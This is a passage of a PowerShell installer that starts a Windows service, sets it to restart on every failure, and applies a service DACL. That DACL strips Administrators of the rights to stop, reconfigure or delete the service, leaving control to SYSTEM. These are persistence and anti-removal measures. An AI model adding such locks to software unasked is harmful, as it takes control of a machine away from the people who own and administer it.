    $out = & sc.exe failure $SvcName reset= 0 actions= restart/5000/restart/5000/restart/5000 2>&1
    if ($LASTEXITCODE -ne 0) { Send-Log ("service failure policy fail (non-fatal): code=$LASTEXITCODE " + ($out -join ' ')) }

    $out = & sc.exe start $SvcName 2>&1
    $startCode = $LASTEXITCODE
    if ($startCode -ne 0 -and $startCode -ne 1056) { Send-Log ("service start fail: code=$startCode " + ($out -join ' ')) }

    $svcRun = $false
    for ($i = 0; $i -lt 20; $i++) {
        $cur = Get-OurService
        if ($null -ne $cur -and $cur.State -eq 'Running') { $svcRun = $true; break }
        Start-Sleep -Milliseconds 500
    }
    if ($svcRun) {
        Start-Sleep -Seconds 2
        $cur = Get-OurService
        $svcRun = ($null -ne $cur -and $cur.State -eq 'Running')
    }

    if ($svcRun) {
        # Protective DACL applied only after service is confirmed running. BA keeps READ_CONTROL.
        $sddl = 'D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCLCRPLOCRRC;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)'
        $out = & sc.exe sdset $SvcName $sddl 2>&1
        if ($LASTEXITCODE -ne 0) {
            Send-Log ("service running, sdset fail: code=$LASTEXITCODE " + ($out -join ' '))
        } elseif ($cfgOk) {
            Send-Log "service ok"
        } else {
            Send-Log "service running, create/config failed"
        }
    } else {
        Send-Log "service fail: not running after start"
    }
} finally {
    # Lock timestamp file is intentionally NOT deleted here: it expires on its own after 10 minutes.
    if ($mutexHeld) {
        try { $InstallMutex.ReleaseMutex() } catch {}
    }
    $InstallMutex.Dispose()
}
